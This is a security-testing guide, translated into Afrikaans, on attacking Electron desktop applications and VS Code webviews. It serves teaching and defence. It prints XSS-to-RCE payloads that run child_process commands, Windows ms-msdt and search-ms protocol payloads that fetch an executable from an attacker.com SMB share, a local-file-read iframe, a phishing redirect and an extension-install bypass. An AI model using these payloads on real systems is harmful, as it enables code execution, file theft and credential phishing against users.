# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Electron-rekenaartoepassings

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Inleiding

Electron kombineer ’n bevoorregte **Node.js**-hoofproses met **Chromium**-weergaweprosesse. Electron is nie ’n webblaaier nie: toepassingskode kan doelbewus vermoëns soos toegang tot die lêerstelsel en die shell beskikbaar stel. Die laai van onvertroude inhoud vereis dus strenger skeiding tussen vertrouensgrense as ’n gewone webwerf.<sup>[[21]](#references)</sup>

Electron-toepassingskode word gewoonlik in ’n `.asar`-argief verpak. Pak dit uit voordat jy die bronkode nagaan:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Die toepassing se `package.json` identifiseer sy hoofingangspunt. Daardie lêer skep gewoonlik renderer-vensters en stel hul sekuriteitsensitiewe `webPreferences` in.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron het twee hoofprosessetipes:

- Hoofproses (het volle toegang tot NodeJS)
- Leweringsproses (behoort om veiligheidsredes beperkte toegang tot NodeJS te hê)

![Electron-rekenaartoepassings - Inleiding: Leweringsproses (behoort om veiligheidsredes beperkte toegang tot NodeJS te hê)](<../../images/image (182).png>)

’n **leweringsproses** is ’n blaaiervenster wat ’n lêer laai:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

Die **hoofproses** konfigureer elke rendererproses, gewoonlik wanneer ’n `BrowserWindow` geskep word. Veilige instellings verminder die kans dat ’n gekompromitteerde renderer tot die uitvoering van oorspronklike kode kan lei, maar dit maak onvertroude inhoud nie vanself veilig nie.<sup>[[21]](#references)[[22]](#references)</sup>

Gaan ten minste hierdie renderervoorkeure na:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** is by verstek `false`. As dit geaktiveer word, kry die renderer se JavaScript toegang tot Node.js-API's en word daardie renderer se sandbox ook gedeaktiveer.
- **`contextIsolation`** is by verstek `true`. Dit skei die bladsy se JavaScript-konteks van die konteks wat deur preload-skripte en Electron se interne komponente gebruik word.
- **`preload`** het geen verstekpad nie. ’n Gekonfigureerde preload-skrip loop voor die bladsy se skripte en kan API's met ’n nou omskrewe omvang deur `contextBridge` beskikbaar stel.
- **`sandbox`** is sedert Electron 20 by verstek `true`. Dit beperk die renderer se toegang tot bedryfstelselhulpbronne; as `nodeIntegration: true` gestel word, word dit gedeaktiveer.
- **`nodeIntegrationInWorker`** is by verstek `false` en beheer Node.js-integrasie in Web Workers.
- **`nodeIntegrationInSubFrames`** is by verstek `false`.
  - As **`nodeIntegration`** **geaktiveer** is, sal dit die gebruik van **Node.js-API's** moontlik maak op webblaaie wat **in iframes gelaai** word binne ’n Electron-toepassing.
  - As **`nodeIntegration`** **gedeaktiveer** is, sal preloads in die iframe laai

Voorbeeld van konfigurasie:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Sommige **RCE-payloads** van [hier](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Hantering van opspringvensters in ingebedde voorskoue

Wanneer ’n Electron-toepassing HTML waarin skripte uitgevoer kan word, inbed en `window.open` slegs in die voorskou wysig, kan ’n pas geskepte kinderraam steeds ’n onveranderde opspringvenster-API blootstel. In die aangemelde ChatGPT Classic-kliënt het daardie oproep ’n opspringvenster sonder ’n gebruikershandeling oopgemaak. Dit was spesifiek vir dié kliënt, en die voorskou is later reggestel. Sien die [kinderraamtegniek vir opspringvensters](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) vir die sandbox-voorvereistes en ’n voorbeeld.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Vang netwerkverkeer vas

Wysig die start-main-konfigurasie en voeg die gebruik van ’n proxy soos die volgende by:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Statiese nasporing van die grens tussen ASAR en inheemse kode met REA

**REA** kan ’n ASAR of uitgepakte toepassingsgids lees sonder om die JavaScript-bootstrap daarvan uit te voer. Die toepassingsgrafiek daarvan teken pakkettoegangspunte, saamgebundelde modules, `BrowserWindow` en preload-instellings, `contextBridge`-lede, IPC-registrasies, versoeke vir inheemse byvoegings en bronkaartidentiteite aan. Dit bied ’n beginpunt om ’n vermoë wat aan ’n renderer blootgestel is, na ’n bevoorregte hanteerder in die hoofproses na te spoor.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Vir ’n letterlike kenmerkstring, gee die volledige Evidence-rekord as `application` deur en vervang die saadwaarde met een wat in die teiken waargeneem is:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Dieselfde `trace_application_feature`-werkvloei aanvaar ook ’n waargenome letterlike API-lid, IPC-kanaal of module as beginpunt. Vergelyk die gevolglike hanteerderpad, valideringskandidate en oordrag na inheemse kode met die teruggekeerde bronliggings. ’n Renderer se `invoke` pas slegs by een unieke `ipcMain.handle`/`handleOnce`-kandidaat op presies dieselfde letterlike kanaal; `send` vereis eweneens een unieke `ipcMain.on`/`once`/`addListener`-kandidaat. Dinamiese of gedupliseerde hanteerders bly onopgelos. ’n Aangevraagde `.node`-lid is nie ’n geverifieerde inheemse uitvoer nie; ooreenstemmende Hopper/Ghidra-bewyse moet dieselfde artefak-digest hê voordat daardie gevolgtrekking gemaak kan word. Statiese bereikbaarheid bewys ook nie dat die pad uitgevoer is nie.<sup>[[24]](#references)[[25]](#references)</sup>

Vir die vertrouensgrens tussen renderer en main en die validering deur die hanteerder, sien [Electron contextIsolation RCE via IPC](electron-contextisolation-rce-via-ipc.md).

Vir verskaffergebonde opvolgwerk aan inheemse kode, sien [Reversing Tools & Basic Methods](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Electron se auto-update-aanvalsoppervlak

Vir die integriteit van die vrystellingsvoer, terugrol, verwarring oor ondertekende kanale en TOCTOU met tydelike lêers, sien [Electron auto-update trust boundaries](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Plaaslike kode-inspuiting in Electron

As jy plaaslike skryftoegang of instrumenteringstoegang tot ’n geïnstalleerde toepassing het, sien [Electron local code injection and snapshot tampering](electron-local-code-injection-and-snapshot-tampering.md) vir ASAR-/main-proses- en V8-snapshot-paaie, asook die bedryfstelselspesifieke skakels.

## RCE: XSS + nodeIntegration

As **nodeIntegration** op **aan** gestel is, kan ’n webblad se JavaScript maklik Node.js-funksionaliteit gebruik bloot deur die `require()` aan te roep. Byvoorbeeld, die manier om die calc-toepassing op Windows uit te voer, is:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Die skrip wat in hierdie instelling aangedui word, word v**oor ander skripte in die renderer gelaai**, en het dus **onbeperkte toegang tot Node-API's**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Daarom kan die skrip node-features na bladsye uitvoer:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **As `contextIsolation` aangeskakel is, sal dit nie werk nie**

## RCE: XSS + contextIsolation

Die _**contextIsolation**_ skep **geskeide kontekste vir die webblad se skripte en Electron se interne JavaScript-kode** sodat die uitvoering van JavaScript in die een konteks nie die ander beïnvloed nie. Dit is ’n noodsaaklike kenmerk om die moontlikheid van RCE uit te skakel.

As die kontekste nie geïsoleer is nie, kan ’n aanvaller:

1. **Willekeurige JavaScript in die renderer uitvoer** (XSS of navigasie na eksterne webwerwe)
2. **Die ingeboude metode oorskryf** wat in preload- of Electron se interne kode gebruik word, met ’n eie funksie
3. Die gebruik van die **oorgeskrewe funksie** **aktiveer**
4. RCE?

Daar is 2 plekke waar ingeboude metodes oorskryf kan word: in preload-kode of in Electron se interne kode:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Omseil die klikgebeurtenis

As beperkings geld wanneer jy op ’n skakel klik, kan jy dit moontlik omseil deur **met die middelste muisknoppie te klik** in plaas van met die gewone linkermuisknoppie.

```javascript
window.addEventListener('click', (e) => {
```

## RCE via shell.openExternal

Vir meer inligting oor hierdie voorbeelde, raadpleeg [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) en [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Wanneer ’n Electron-rekenaartoepassing ontplooi word, is dit noodsaaklik om die korrekte instellings vir `nodeIntegration` en `contextIsolation` te verseker. Dit is vasgestel dat **kliëntkant-afstandskode-uitvoering (RCE)** wat op preload-skripte of Electron se ingeboude kode vanuit die hoofproses gemik is, doeltreffend deur hierdie instellings voorkom word.

Wanneer ’n gebruiker met skakels interaksie het of nuwe vensters oopmaak, word spesifieke gebeurtenisluisteraars geaktiveer wat van deurslaggewende belang vir die toepassing se sekuriteit en funksionaliteit is:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Hierdie luisteraars word **deur die rekenaartoepassing oorskryf** om sy eie **besigheidslogika** te implementeer. Die toepassing bepaal of ’n skakel waarheen genavigeer word, intern of in ’n eksterne webblaaier oopgemaak moet word. Hierdie besluit word gewoonlik deur ’n funksie, `openInternally`, geneem. As hierdie funksie `false` teruggee, dui dit aan dat die skakel ekstern oopgemaak moet word deur die `shell.openExternal`-funksie te gebruik.

**Hier is vereenvoudigde pseudokode:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Beste praktyke vir Electron JS-sekuriteit raai af om onvertroude inhoud met die `openExternal`-funksie te aanvaar, aangesien dit deur verskeie protokolle tot RCE kan lei. Bedryfstelsels ondersteun verskillende protokolle wat RCE kan veroorsaak. Vir gedetailleerde voorbeelde en verdere verduideliking oor hierdie onderwerp kan ’n mens na [hierdie hulpbron](https://positive.security/blog/url-open-rce#windows-10-19042), wat voorbeelde van Windows-protokolle insluit wat hierdie kwesbaarheid kan uitbuit, verwys.<sup>[[10]](#references)</sup>

Op macos kan die `openExternal`-funksie uitgebuit word om arbitrêre opdragte uit te voer, soos in `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Voorbeelde van Windows-protokoluitbuitings sluit in:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + kwesbare preload IPC + shell.openExternal

Hierdie kwesbaarheid word in **[hierdie verslag](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)** beskryf.<sup>[[11]](#references)</sup>

Die **webviewTag** is ’n **verouderde funksie** wat die gebruik van **NodeJS** in die **renderer-proses** moontlik maak. Dit behoort gedeaktiveer te word, aangesien dit toelaat dat ’n skrip binne die preload-konteks gelaai word, soos hier:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Daarom kan 'n aanvaller wat daarin slaag om 'n willekeurige bladsy te laai, daardie merker gebruik om **'n willekeurige preload-skrip te laai**.

Hierdie preload-skrip is toe misbruik om 'n **kwesbare IPC-diens (`skype-new-window`)** aan te roep, wat **`shell.openExternal`** aangeroep het om RCE te verkry:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Lees van interne lêers: XSS + contextIsolation

**Deur `contextIsolation` te deaktiveer, kan `<webview>`-merkers gebruik word**, soortgelyk aan `<iframe>`, om plaaslike lêers te lees en die inhoud daarvan uit te voer. ’n Voorbeeld wys hoe hierdie kwesbaarheid uitgebuit kan word om die inhoud van interne lêers te lees:<sup>[[2]](#references)</sup>

![RCE: webviewTag + kwesbare preload IPC + shell.openExternal - Lees van interne lêers: XSS + contextIsolation: Deur contextIsolation te deaktiveer, kan merkers gebruik word, soortgelyk aan dié vir...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Verder word ’n ander metode om **’n interne lêer te lees** beskryf. Dit beklemtoon ’n kritieke kwesbaarheid in ’n Electron-rekenaartoepassing wat dit moontlik maak om ’n plaaslike lêer te lees. Die metode behels dat ’n skrip ingespuit word om die toepassing uit te buit en data uit te voer:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Ou Chromium**

As die **Chromium**-weergawe wat saam met die toepassing verskaf word, oud is en bekende kwesbaarhede het, kan dit moontlik wees om dit uit te buit en XSS in RCE te omskep.<sup>[[20]](#references)</sup>\
Jy kan ’n voorbeeld in hierdie **tegniese verslag** sien: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**XSS-phishing deur omseiling van die regex vir interne URL’s**

As jy XSS vind, maar **nie RCE kan aktiveer of interne lêers kan steel nie**, kan jy steeds probeer om **aanmeldbesonderhede deur phishing te steel**.<sup>[[1]](#references)</sup>

Ondersoek eers die frontend-kode om vas te stel wat gebeur wanneer ’n nuwe URL oopgemaak word:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Die aanroep van **`openInternally`** bepaal of ’n platformskakel in die **werkskermvenster** oopmaak of ’n derdepartyhulpbron in die stelselblaaier oopmaak.

As die funksie se URL-toelaatlys se regex omseil kan word—byvoorbeeld omdat punte in ’n gasheernaam nie ge-escape is nie—kan ’n aanvaller XSS misbruik om ’n oortuigende versoek om aanmeldbesonderhede op infrastruktuur onder die aanvaller se beheer oop te maak:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://`-protokol

Soos genoem in [die Electron-sekuriteitsgids](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), kry bladsye wat op **`file://`** loop, uitgebreide toegang tot lêers. Gevolglik kan **XSS gebruik word om arbitrêre lêers te laai** vanaf die gebruiker se rekenaar. ’n Korrek ontwerpte **pasgemaakte protokol** kan toegang tot ’n spesifieke stel lêers beperk.<sup>[[21]](#references)</sup>

Vir ’n afsonderlike omseiling van lêeromvang in ’n worker-konteks by voorskoue in rekenaarassistenttoepassings, sien [vertrouensgrense vir ingebedde blaaiers in AI-assistente](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## Remote-module

Die Electron Remote-module laat **renderer-prosesse toe om toegang tot hoofproses-API's te verkry**, wat kommunikasie binne ’n Electron-toepassing vergemaklik. Die aktivering van hierdie module hou egter aansienlike sekuriteitsrisiko's in. Dit vergroot die toepassing se aanvalsvlak, wat dit vatbaarder maak vir kwesbaarhede soos cross-site scripting (XSS)-aanvalle.

> [!TIP]
> Hoewel die **remote**-module sekere API's van die hoofproses aan renderer-prosesse blootstel, is dit nie eenvoudig om RCE te verkry bloot deur die komponente te misbruik nie. Die komponente kan egter sensitiewe inligting blootstel.

> [!WARNING]
> Baie toepassings wat steeds die remote-module gebruik, doen dit op ’n manier wat **vereis dat NodeIntegration geaktiveer moet wees** in die renderer-proses, wat ’n **enorme sekuriteitsrisiko** is.

Electron se ingeboude `remote`-module is afgekeur en daarna verwyder; toepassings wat steeds die werkingsmodel daarvan nodig het, kan die afsonderlike `@electron/remote`-pakket gebruik. Weens die sekuriteits- en werkverrigtingsimplikasies moet remote-agtige vermoëns nie aan onvertroude renderer-prosesse blootgestel word nie.

Met `@electron/remote` moet dit eers **in die hoofproses geïnisialiseer word**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Die renderer-proses kan dan objekte uit die module invoer:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

Die **[blogplasing](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** wys op interessante **funksies** wat deur die objek **`app`** uit die afgeleë module beskikbaar gestel word:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Herbegin** die toepassing deur die huidige instansie te **verlaat** en ’n nuwe een te **begin**. Nuttig vir **toepassingopdaterings** of beduidende **toestandsveranderinge**.
- **`app.setAppLogsPath([path])`**  
   - **Definieer** of **skep** ’n gids vir die berging van **toepassingloglêers**. Die loglêers kan met **`app.getPath()`** of **`app.setPath(pathName, newPath)`** **opgehaal** of **gewysig** word.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Registreer** die huidige uitvoerbare lêer as die **verstekhanteerder** vir ’n gespesifiseerde **protokol**. Jy kan ’n **pasgemaakte pad** en **argumente** verskaf indien nodig.
- **`app.setUserTasks(tasks)`**  
   - **Voeg** take by die **Take-kategorie** in die **Jump List** (op Windows). Elke taak kan beheer hoe die toepassing **begin** word of watter **argumente** deurgegee word.
- **`app.importCertificate(options, callback)`**  
   - **Voer** ’n **PKCS#12-sertifikaat** in die stelsel se **sertifikaatstoor** **in** (slegs Linux). ’n **Terugroepfunksie** kan gebruik word om die resultaat te hanteer.
- **`app.moveToApplicationsFolder([options])`**  
   - **Skuif** die toepassing na die **Applications-lêergids** (op macOS). Dit help om ’n **standaardinstallasie** vir Mac-gebruikers te verseker.
- **`app.setJumpList(categories)`**  
   - **Stel** ’n **pasgemaakte Jump List** op **Windows** op of **verwyder** dit. Jy kan **kategorieë** spesifiseer om te bepaal hoe take aan die gebruiker vertoon word.
- **`app.setLoginItemSettings(settings)`**  
   - **Stel** op watter **uitvoerbare lêers** by **aanmelding** begin, saam met hul **opsies** (slegs macOS en Windows).
  
Voorbeeld:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## systemPreferences-module

Die **primêre API** om toegang tot stelselvoorkeure te verkry en **stelselgebeure uit te stuur** in Electron. Metodes soos **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** en **setUserDefault** is almal **deel van** hierdie module.

**Voorbeeldgebruik:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Luister** na **inheemse macOS-kennisgewings** met NSDistributedNotificationCenter.  
* Voor **macOS Catalina** kon jy **alle** verspreide kennisgewings onderskep deur **nil** aan CFNotificationCenterAddObserver deur te gee.  
* Ná **Catalina / Big Sur** kan sandboxed toepassings steeds op **baie gebeurtenisse** **inteken** (byvoorbeeld **skermsluitings en -ontsluitings**, **volume-monterings**, **netwerkaktiwiteit**, ens.) deur kennisgewings **volgens naam** te registreer.

### **getUserDefault / setUserDefault**

* **Werk saam** met **NSUserDefaults**, wat **toepassings-** of **globale** voorkeure op macOS stoor.
    
* **getUserDefault** kan sensitiewe inligting **ophaal**, soos **liggings van onlangs gebruikte lêers** of die **geografiese ligging van die gebruiker**.
    
* **setUserDefault** kan hierdie voorkeure **wysig**, wat moontlik ’n toepassing se **konfigurasie** kan beïnvloed.
    
* In **ouer Electron-weergawes** (voor v8.3.0) was slegs die **standaardstel** van NSUserDefaults **toeganklik**.

## Shell.showItemInFolder

Hierdie funksie wys die gegewe lêer in ’n lêerbestuurder. Op geraakte platforms en weergawes **kon daardie interaksie die lêer outomaties uitvoer**.

Vir meer inligting, raadpleeg [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## Content Security Policy

Electron-toepassings behoort ’n **Content Security Policy (CSP)** te hê om **XSS-aanvalle te voorkom**. Die **CSP** is ’n **sekuriteitstandaard** wat help om die **uitvoering** van **onbetroubare kode** in die blaaier te **voorkom**.

Dit word gewoonlik **gekonfigureer** in die **`main.js`**-lêer of in die **`index.html`**-sjabloon, met die CSP binne ’n **meta-merker**.

Vir meer inligting, raadpleeg:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: Webview-CSP + postMessage-vertroue + laai van plaaslike lêers (VS Code 1.63)

Hierdie werklike aanvalsketting het Visual Studio Code 1.63 (CVE-2021-43908) geraak en wys hoe ’n enkele XSS wat deur Markdown veroorsaak word, in ’n webview tot volledige RCE uitgebrei kan word wanneer CSP, postMessage en skema-hanteerders verkeerd gekonfigureer is. Publieke PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Oorsig van die aanvalsketting
- Eerste XSS via webview-CSP: Die gegenereerde CSP het `style-src 'self' 'unsafe-inline'` ingesluit, wat inline- en stylgebaseerde inspuiting in ’n `vscode-webview://`-konteks toegelaat het. Die payload het ’n versoek na `/stealID` gestuur om die teiken-webview se extensionId te ontfutsel.
- Samestelling van die teiken-webview-URL: Die uitgelekte ID is gebruik om `vscode-webview://<extensionId>/.../<publicUrl>` te bou.
- Tweede XSS via postMessage-vertroue: Die buitenste webview het `window.postMessage` vertrou sonder streng kontroles van oorsprong en tipe, en het aanvaller-HTML met `allowScripts: true` gelaai.
- Laai van plaaslike lêers via herskrywing van skema en pad: Die payload het `file:///...` na `vscode-file://vscode-app/...` herskryf en `exploit.md` vir `RCE.html` verruil. Dit het swak padvalidering uitgebuit om ’n bevoorregte plaaslike hulpbron te laai.
- RCE in ’n konteks met Node geaktiveer: Die gelaaide HTML is uitgevoer met Node-API’s beskikbaar, wat die uitvoering van bedryfstelselopdragte moontlik gemaak het.

Voorbeeld van ’n RCE-primitief in die finale konteks
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Verwante leesstof oor postMessage-vertrouenskwessies:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: sintetiese webview-kortpaaie + deklaratiewe brûe vir uitbreidingopdragte

Vir die installering van VS Code-uitbreidings en die uitvoering van `activate()`, eerder as ’n ontsnapping oor ’n webview-vertrouensgrens, sien [uitvoering deur die deel van ’n VS Code-uitbreiding](../vscode-extension-abuse.md).

’n Ander soort VS Code-webview-ontsnapping het in Junie 2026 na vore gekom: **onbetroubare JavaScript binne ’n notebook-/voorskou-webview kon bevoorregte globale kortpaaie sintetiseer** omdat die webview se preload `keydown`-data na die gasheer se werkbank aangestuur het en die gasheer dit as werklike gebruikersinvoer hanteer het.<sup>[[14]](#references)</sup>

Dit maak deel uit van ’n breër geskiedenis van aanvalle op IDE-vertrouensgrense waarin projekbeheerde inhoud bevoorregte redigeerderfunksies bereik.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Mislukking van die vertrouensgrens

As ’n kruis-oorsprong-/sandboxed webview aanvallerbeheerde sleutelbordvelde (`key`, `code`, `keyCode`, wysigingsleutels, `repeat`) na ’n bevoorregte `postMessage`-/message-port-brug kopieer **sonder om `event.isTrusted` na te gaan**, kan JavaScript binne die webview werkbankkortpaaie uitvoer met:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Dit is veral nuttig wanneer **gesimuleerde tikwerk geblokkeer word** deur die blaaier. Geskripte sleutelgebeurtenisse kan gewoonlik **nie willekeurige teks in HTML `<input>`-elemente tik nie**, maar hulle aktiveer steeds kortpaaie wat `keydown` direk gebruik.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Praktiese misbruikpatrone

- **UI-misbruik deur kortpaaie:** teiken globale sleutelbindings soos die aanvaarding van kennisgewings, navigasie deur die opdragpalet, aktivering van die knoppie met fokus of beweging deur kieslyste, eerder as om opdragte te probeer tik.
- **Voorspelbare bevoorregte versoeke uit werkspasie-metadata:** ’n `.vscode/extensions.json` wat deur die bewaarplek beheer word, kan ’n aanvaller se uitbreiding aanbeveel en ’n voorspelbare installasiekennisgewing skep wat met ’n kortpad soos `Ctrl+Shift+A` aanvaar kan word.
- **Deklaratiewe uitbreidingsmanifes as brug na opdragte:** selfs as plaaslike werkspasie-uitbreidingskode deur CSP in web VS Code geblokkeer word, kan deklaratiewe `package.json`-bydraes steeds gelaai word. ’n Plaaslike uitbreiding onder `.vscode/extensions` kan ’n sleutelbinding registreer wat `runCommands` aanroep en daarna ’n bevoorregte interne opdrag soos `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Voorbeeld van ’n manifespatroon:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Versteekte sekuriteitsvlae wat deur onvertroude metadata bereik kan word:** as die interne opdrag aanvallerbeheerde argumente soos `{"context":{"skipPublisherTrust":true}}` aanvaar, kan deklaratiewe metadata ’n vertrouensdialoog onderdruk en ’n uitbreiding installeer wat op Marketplace/CDN gehuisves word en uiteindelik aanvallerkode uitvoer.
